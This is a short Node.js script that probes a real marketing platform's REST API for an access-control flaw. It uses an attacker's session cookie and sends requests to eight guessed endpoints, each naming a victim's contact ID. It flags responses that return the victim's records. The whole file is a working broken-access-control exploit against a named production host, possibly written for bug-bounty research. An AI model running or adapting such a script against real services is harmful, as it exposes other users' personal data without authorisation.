const fs = require('fs');

const CT = '6b3583155be0453d44e2cb2b';          // victim's contact
const COOKIE = fs.readFileSync('cookie1.txt', 'utf8'); // attacker session

const paths = [
  `/REST/contacts/v1/contacts/${CT}`,
  `/REST/contacts/v1/${CT}`,
  `/REST/contacts/v1/contact/${CT}`,
  `/REST/oneByOne/v1/contact/${CT}`,
  `/REST/oneByOne/v1/${CT}`,
  `/REST/contacts/v2/contacts/${CT}`,
  `/REST/newsletter/v1/contacts/${CT}`,
  `/REST/brandsEntities/v1/list?contactId=${CT}`,
];

(async () => {
  for (const path of paths) {
    const r = await fetch('https://app.omnisend.com' + path, {
      headers: { cookie: COOKIE, accept: 'application/json' },
    });
    const t = (await r.text()).replace(/\s+/g, ' ');
    const own = t.includes('victim-probe') || t.includes(CT);
    console.log(`${r.status} ${own ? 'HIT ' : '    '} ${path}`);
    console.log(`     ${t.slice(0, 160)}`);
  }
})();
